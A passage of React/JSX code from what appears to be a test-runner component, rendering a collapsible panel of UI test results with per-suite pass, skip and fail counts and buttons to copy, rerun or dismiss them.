                <div key={i} style={{ fontSize: 10, color: "#f87171", padding: "3px 0", lineHeight: 1.4 }}>
                  ✗ <span style={{ fontWeight: 600 }}>[{r.suite}]</span> {r.name}
                  {r.error && <div style={{ fontSize: 9, color: "#f87171", opacity: 0.7, paddingLeft: 12 }}>↳ {r.error}</div>}
                </div>
              ))}
            </div>
          )}
        </div>
      )}

      {/* Results panel */}
      {results && (
        <div style={{ borderRadius: 10, background: "rgba(15,23,42,0.97)", border: `1px solid ${failed > 0 ? "rgba(239,68,68,0.5)" : "rgba(16,185,129,0.5)"}`, boxShadow: "0 8px 40px rgba(0,0,0,0.5)", backdropFilter: "blur(12px)", overflow: "hidden", maxHeight: expanded ? "80vh" : "auto", display: "flex", flexDirection: "column" }}>
          {/* Header */}
          <div onClick={() => setExpanded((v) => !v)} style={{ padding: "10px 14px", display: "flex", alignItems: "center", gap: 8, cursor: "pointer", borderBottom: expanded ? "1px solid rgba(255,255,255,0.1)" : "none" }}>
            <span style={{ fontSize: 14 }}>{failed > 0 ? "❌" : "✅"}</span>
            <span style={{ fontSize: 12, fontWeight: 700, color: "#fff" }}>UI Tests: {passed}/{total}</span>
            {skippedCount > 0 && <span style={{ fontSize: 9, color: "#94a3b8", fontWeight: 600 }}>⏭️ {skippedCount} skipped</span>}
            <span style={{ fontSize: 9, color: "rgba(255,255,255,0.5)" }}>{(totalMs / 1000).toFixed(1)}s · v{VELA_VERSION}</span>
            <div style={{ flex: 1 }} />
            <button onClick={(e) => { e.stopPropagation(); copyResults(); }} style={{ background: "rgba(255,255,255,0.15)", border: "1px solid rgba(255,255,255,0.2)", color: "#fff", padding: "2px 8px", borderRadius: 4, cursor: "pointer", fontSize: 9, fontFamily: FONT.mono }}>{copied ? "Copied!" : "📋"}</button>
            <button onClick={(e) => { e.stopPropagation(); run(); }} style={{ background: "rgba(255,255,255,0.15)", border: "1px solid rgba(255,255,255,0.2)", color: "#fff", padding: "2px 8px", borderRadius: 4, cursor: "pointer", fontSize: 9, fontFamily: FONT.mono }}>🔄</button>
            <button onClick={(e) => { e.stopPropagation(); setResults(null); setExpanded(false); }} style={{ background: "none", border: "none", color: "rgba(255,255,255,0.4)", cursor: "pointer", fontSize: 12, padding: "0 2px" }}>✕</button>
          </div>

          {/* Expanded results */}
          {expanded && (
            <div style={{ overflowY: "auto", maxHeight: "60vh", padding: "6px 0" }}>
              {Object.entries(suites).map(([name, tests]) => {
                const suiteFailed = tests.filter((t) => t.pass === false).length;
                const suiteSkipped = tests.filter((t) => t.pass === "skip").length;
                const suitePassed = suiteFailed === 0;
                return (
                  <div key={name} style={{ padding: "4px 14px" }}>
                    <div style={{ fontSize: 10, fontWeight: 700, color: suitePassed ? "#34d399" : "#f87171", padding: "4px 0", display: "flex", alignItems: "center", gap: 6 }}>
                      <span>{suitePassed ? "✅" : "❌"}</span>
                      <span>{name}</span>
                      <span style={{ fontSize: 8, color: "rgba(255,255,255,0.3)" }}>{tests.length} tests{suiteFailed > 0 ? `, ${suiteFailed} failed` : ""}{suiteSkipped > 0 ? `, ${suiteSkipped} skipped` : ""}</span>
                    </div>
                    {tests.map((t, i) => (
                      <div key={i} style={{ fontSize: 9, padding: "2px 0 2px 18px", color: t.pass === true ? "rgba(255,255,255,0.5)" : t.pass === "skip" ? "#94a3b8" : "#f87171", lineHeight: 1.5 }}>
                        {t.pass === true ? "✓" : t.pass === "skip" ? "⏭️" : "✗"} {t.name} <span style={{ color: "rgba(255,255,255,0.2)" }}>{t.ms}ms</span>
                        {t.error && <div style={{ color: t.pass === "skip" ? "#94a3b8" : "#f87171", fontSize: 8, paddingLeft: 12 }}>↳ {t.error}</div>}
                      </div>
                    ))}
                  </div>
                );
              })}
            </div>
          )}
        </div>
      )}
    </div>
  );
}
